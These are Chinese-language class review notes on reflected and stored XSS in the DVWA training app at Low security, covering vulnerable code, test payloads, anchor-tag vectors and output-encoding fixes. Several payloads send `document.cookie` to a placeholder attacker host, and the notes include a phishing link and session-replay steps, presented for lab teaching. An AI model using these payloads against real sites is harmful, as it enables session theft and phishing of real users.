---
tags:
  - 上课
published: 2026-12-15
title: XSS（反射型 ｜ 存储型）
category: 渗透测试
---

**DVWA Low 级别 XSS（反射型 / 存储型）复习笔记**

**一句话记忆**：DVWA 的 Low 级别对 XSS 是“刻意不设防”——反射型把 `$_GET['name']` 原样拼进 `<pre>Hello ...</pre>`，存储型把留言板输入原样入库、原样出库。两者在 low 下的根因相同：**零过滤、零编码**，区别只在于恶意脚本是“一次性反射”还是“入库持久化”。


### 一、漏洞档案（考试速查）

| 项目 | 反射型 XSS（XSS - Reflected） | 存储型 XSS（XSS - Stored） |
|---|---|---|
| **DVWA 模块** | `vulnerabilities/xss_r/` | `vulnerabilities/xss_s/` |
| **输入位置** | URL 的 `name` 参数（GET） | 留言板的 Name / Message 字段（POST） |
| **输出位置** | 当前页面 `<pre>Hello [name]</pre>` | 留言板页面，**所有访客**访问时渲染 |
| **Low 级别过滤** | **无任何过滤或转义**，`$_GET['name']` 直接拼接输出 | **入库、出库均无过滤**，输入原样存入 MySQL 并原样渲染 |
| **额外“降防”** | 代码显式发送 `header("X-XSS-Protection: 0")`，**禁用浏览器内置 XSS 过滤器** | 同左，浏览器防护同样被关闭 |
| **触发方式** | 诱导受害者点击构造好的恶意 URL | 提交一次恶意留言，**之后每个访客都会触发** |
| **危害定性** | 一次性、需要用户点击，常被定为**中危** | 持久化、影响所有访客，通常定为**高危** |
| **典型 Payload** | `<script>alert(1)</script>` | 同左，或 Cookie 窃取脚本 |
| **Low 级别修复** | `htmlspecialchars($_GET['name'], ENT_QUOTES, 'UTF-8')` | 同左，配合预处理语句入库 |


### 二、原理：同一个根因，两种传播形态

**反射型 XSS（Low）的代码本质**

`vulnerabilities/xss_r/source/low.php` 的关键逻辑只有几行：

```php
header("X-XSS-Protection: 0");          // 浏览器防护被显式关闭
if (array_key_exists("name", $_GET) && $_GET['name'] != NULL) {
    $html .= '<pre>Hello ' . $_GET['name'] . '</pre>';   // 零过滤、零编码
}
```

`$_GET['name']` 被直接拼进 HTML 响应体，浏览器会把它当作页面结构的一部分来解析。因此 `<script>alert(1)</script>` 进入响应后会被当作 JavaScript 执行。**“反射”的含义**：恶意脚本从 URL 进来，服务器把它“反射”回浏览器，不落地存储。

**存储型 XSS（Low）的代码本质**

留言板模块在 Low 级别下，`Name` 和 `Message` 被直接写入数据库，页面渲染时又从数据库读出并原样输出到 HTML 中。整个过程没有任何 `htmlspecialchars()` 或输入过滤。因此恶意脚本一旦提交，就**驻留在数据库中**，每次有人访问留言板都会触发。**“存储”的含义**：脚本先入数据库，再随页面渲染“持久化”地返回给每一个访客。

**Low 级别的共同“助攻”**：`X-XSS-Protection: 0` 头。现代浏览器默认会拦截一些反射型 XSS，但这个响应头明确告诉浏览器**不要做任何自动 XSS 防护**，从而把 low 级别的可利用性拉到最大。


### 三、手动触发流程（Low 级别）

#### 反射型 XSS（XSS - Reflected）

**Step 1**：将 DVWA Security 设为 **Low**，进入 **XSS (Reflected)** 模块。

**Step 2**：在 “What’s your name?” 输入框中提交基础验证 payload：

```html
<script>alert('XSS')</script>
```

点击 Submit，浏览器弹出 alert 弹窗，即确认反射型 XSS 存在。

**Step 3（理解“反射”路径）**：观察 URL，`name` 参数的值被原样反射到页面中。恶意链接的构造方式就是把 payload 放进 URL：

```text
http://<靶机IP>/dvwa/vulnerabilities/xss_r/?name=<script>alert(document.cookie)</script>
```

攻击者把这个链接发给受害者，受害者点击后在**已登录 DVWA 的浏览器**中执行脚本。

#### 存储型 XSS（XSS - Stored）

**Step 1**：切换到 **XSS (Stored)** 模块，Low 级别不变。

**Step 2**：在留言板的 **Message** 字段中输入：

```html
<script>alert('Stored XSS')</script>
```

Name 字段任意填写，点击 **Sign Guestbook** 提交。

**Step 3**：提交后页面立即渲染出留言内容，同时弹窗触发。**刷新页面，弹窗仍然再次出现**——这是存储型与反射型在现象上的关键区别：脚本已经写入数据库，不再依赖 URL 参数。


### 四、Low 级别下的利用演示：Cookie 窃取

DVWA 的 Low 级别 XSS 之所以在教学中被反复使用，是因为它可以直接演示**会话 Cookie 窃取**。反射型和存储型都可以承载同一类 payload，区别在于投递方式。

**反射型投递**：构造恶意 URL，把 payload 放在 `name` 参数中，诱导已登录用户点击。

**存储型投递**：直接把 payload 写入留言板，任何访问留言板的已登录用户都会自动触发，无需点击链接。

**Cookie 外带 payload（两种类型通用）**：

```html
<script>
new Image().src = 'http://<攻击机IP>:<端口>/steal?c=' + encodeURIComponent(document.cookie);
</script>
```

或使用 `fetch` 的等价写法：

```html
<script>
fetch('http://<攻击机IP>/steal?c=' + document.cookie);
</script>
```

受害者浏览器执行后，会把当前 DVWA 域名下的 Cookie（包含 `PHPSESSID` 和 `security=low`）以 HTTP 请求形式发送到攻击者控制的监听端。攻击者在 Metasploitable 2 靶场上收到 `PHPSESSID` 后，可将该 Cookie 填入自己的浏览器，**直接复用受害者的已登录会话**，无需重新认证。

**Low 级别下该利用成立的两个前提**：① Cookie 未设置 `HttpOnly`；② 浏览器防护被 `X-XSS-Protection: 0` 关闭。这两个条件在 DVWA Low 下同时满足，因此 Cookie 窃取可以完整走通。

### 五、a 标签转链接（DVWA Low 级别 XSS 的 HTML 载体）

**一句话记忆**：DVWA Low 下没有任何过滤，输入里的 `<a href="...">文字</a>` 会被浏览器原样解析成**可点击链接**。`href` 里放普通 URL 就是钓鱼/跳转链接，放 `javascript:` 伪协议就是“点一下执行 JS”。它不改变 XSS 的根因，只是把“自动执行的 `<script>`”换成了“需要点击的链接载体”。

---

#### 1. 原理：为什么 `<a>` 能当 XSS 载体

Low 级别的反射型和存储型都是**输出未编码**，浏览器会把用户输入当作 HTML 解析。因此：

- `<a href="http://evil.example">点我</a>` → 页面出现一个可点击链接，诱导受害者点击后跳转到攻击者站点；
- `<a href="javascript:alert(document.cookie)">点我</a>` → 点击后执行 `javascript:` 伪协议中的 JS，等价于一次 XSS；
- 如果目标站点只过滤了 `<script>` 而没过滤 `<a>`，`a` 标签就是常见绕过载体。DVWA Low 连 `<script>` 都不过滤，`a` 标签自然直接可用。

**与 `<script>` 的关键差异**：`<script>` 是页面加载即自动执行；`<a>` 通常需要**用户点击**才触发 `javascript:`，因此更适合钓鱼、CSRF、社工场景，而不是“打开页面就拿 Cookie”。

---

#### 2. 反射型投递（XSS - Reflected，Low）

在 `name` 参数中直接放 `a` 标签，URL 需编码：

```text
http://<靶机IP>/dvwa/vulnerabilities/xss_r/?name=%3Ca%20href%3D%22javascript%3Aalert(document.cookie)%22%3E%E7%82%B9%E6%88%91%3C%2Fa%3E
```

解码后即：

```html
<a href="javascript:alert(document.cookie)">点我</a>
```

页面 `<pre>Hello ...</pre>` 中会渲染出一个“点我”链接，受害者点击后弹窗显示当前 Cookie。

---

#### 3. 存储型投递（XSS - Stored，Low）

在留言板 **Message** 字段直接提交：

```html
<a href="javascript:alert('Stored XSS')">点我触发</a>
```

提交后留言板渲染出可点击链接；**刷新页面链接仍在**，因为已经入库。任何访客点击都会触发。也可做成钓鱼链接：

```html
<a href="http://<攻击机IP>/phish">登录已过期，请重新登录</a>
```

或结合 `javascript:` 外带 Cookie：

```html
<a href="javascript:fetch('http://<攻击机IP>/steal?c='+document.cookie)">点我</a>
```

---

#### 4. 检测与修复

- **检测特征**：页面输出中出现未转义的 `<a href=`，尤其 `href` 值为 `javascript:`、`data:` 或外部可疑域名。
- **Low 修复**：输出时用 `htmlspecialchars($input, ENT_QUOTES, 'UTF-8')`，`<a>` 会被转义成文本，不再解析为标签。
- **更严格**：若业务允许用户发链接，应对 `href` 做**协议白名单**（只允许 `http://`、`https://`），拒绝 `javascript:`、`data:` 等伪协议。

### 六、考前速记卡片

> **DVWA Low XSS = 零过滤 + 零编码 + 浏览器防护被关。反射型走 URL，存储型走数据库。**
>
> - 反射型代码：`echo '<pre>Hello ' . $_GET['name'] . '</pre>'`，**无过滤**；恶意链接 = `?name=<script>...</script>`
> - 存储型代码：留言**入库无过滤、出库无过滤**，一次提交，**所有访客触发**
> - Low 特有：`header("X-XSS-Protection: 0")`，**浏览器 XSS 过滤器被显式禁用**
> - 反射型定性：**一次性、需点击**，通常中危；存储型：**持久化、影响所有访客**，通常高危
> - Cookie 窃取 payload：`new Image().src='http://attacker/steal?c='+document.cookie`，反射型靠链接投递，存储型靠留言板投递
> - Low 修复：**`htmlspecialchars($input, ENT_QUOTES, 'UTF-8')`** 输出编码
> - 易错：**Low 下反射型和存储型的根因是同一个（无输出编码）**，不要因为“反射型不存库”就误以为它的代码路径和存储型完全不同；区别只在**数据是否持久化**，不在**过滤逻辑**。